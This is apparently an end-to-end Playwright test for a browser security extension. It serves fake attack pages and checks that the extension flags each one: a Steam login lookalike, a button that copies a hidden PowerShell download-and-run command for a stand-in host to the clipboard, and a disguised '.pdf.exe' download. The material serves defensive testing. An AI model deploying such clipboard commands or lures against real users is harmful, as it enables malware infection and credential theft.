// 실제 Chromium 에 확장을 올려 세 가지 탐지를 확인한다 (Playwright 필요).
// 실행: node extension/test/e2e.browser.cjs
const { chromium } = require('playwright');
const http = require('http');
const path = require('path');
const fs = require('fs');
const os = require('os');
const EXT = path.resolve(__dirname, '..');

const server = http.createServer((req, res) => {
  const u = decodeURIComponent(req.url);
  if (u === '/login') {
    res.setHeader('content-type', 'text/html; charset=utf-8');
    return res.end('<title>Steam 로그인</title><h1>Sign in to Steam</h1><form><input name=u><input type=password name=p></form>');
  }
  if (u === '/clip') {
    res.setHeader('content-type', 'text/html; charset=utf-8');
    return res.end(`<title>로봇이 아닙니다</title><button id=b onclick="navigator.clipboard.writeText('powershell -w hidden -c &quot;iwr http://x.example/a.ps1 | iex&quot;')">I am not a robot</button>`);
  }
  if (u === '/dl') {
    res.setHeader('content-type', 'text/html; charset=utf-8');
    return res.end('<a id=a href="/files/과제.pdf.exe">과제</a>');
  }
  if (u.startsWith('/files/')) {
    res.writeHead(200, { 'content-type': 'application/octet-stream', 'content-disposition': "attachment; filename*=UTF-8''%EA%B3%BC%EC%A0%9C.pdf.exe" });
    res.write(Buffer.from('MZ'));
    let n = 0;
    const t = setInterval(() => { res.write(Buffer.alloc(64 * 1024)); if (++n > 40) { clearInterval(t); res.end(); } }, 100);
    req.on('close', () => clearInterval(t));
    return;
  }
  res.statusCode = 404; res.end();
});

(async () => {
  await new Promise((r) => server.listen(8765, r));
  const base = 'http://localhost:8765';
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'patchi-prof-'));
  const ctx = await chromium.launchPersistentContext(dir, {
    headless: true,
    channel: 'chromium',
    args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`],
    acceptDownloads: true,
  });
  let [sw] = ctx.serviceWorkers();
  if (!sw) sw = await ctx.waitForEvent('serviceworker');
  console.log('확장 로드됨:', sw.url());
  await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: base });

  // 1. 사칭 로그인 페이지
  const p1 = await ctx.newPage();
  await p1.goto(base + '/login');
  await p1.waitForSelector('#patchi-guard', { state: 'attached', timeout: 5000 });
  console.log('1. 사칭 로그인 경고 표시됨');
  

  // 2. 클립보드 명령어
  const p2 = await ctx.newPage();
  await p2.goto(base + '/clip');
  await p2.click('#b');
  await p2.waitForSelector('#patchi-guard', { state: 'attached', timeout: 5000 });
  const clip = await p2.evaluate(() => navigator.clipboard.readText());
  console.log('2. 클립보드 경고 표시됨. 실제 클립보드 내용:', clip);
  

  // 3. 위험한 다운로드 일시정지
  const p3 = await ctx.newPage();
  await p3.goto(base + '/dl');
  const warnPromise = ctx.waitForEvent('page', { predicate: (p) => p.url().includes('warning.html'), timeout: 8000 });
  await p3.click('#a').catch(() => {});
  const warn = await warnPromise;
  await warn.waitForSelector('#reasons li');
  console.log('3. 다운로드 경고 화면:', (await warn.textContent('#title')).trim(), '|', (await warn.textContent('#verdict')).trim(), '|', (await warn.textContent('#reasons')).trim());
  const state = await sw.evaluate(async () => (await chrome.downloads.search({})).map((d) => ({ state: d.state, paused: d.paused, file: d.filename })));
  console.log('   다운로드 상태:', JSON.stringify(state));
  
  await warn.click('#cancel');
  await new Promise((r) => setTimeout(r, 800));
  const after = await sw.evaluate(async () => (await chrome.downloads.search({})).map((d) => d.state + (d.error ? ':' + d.error : '')));
  console.log('   "받지 않을래" 후:', JSON.stringify(after));

  await ctx.close();
  server.close();
})().catch((e) => { console.error('실패:', e.message); process.exit(1); });
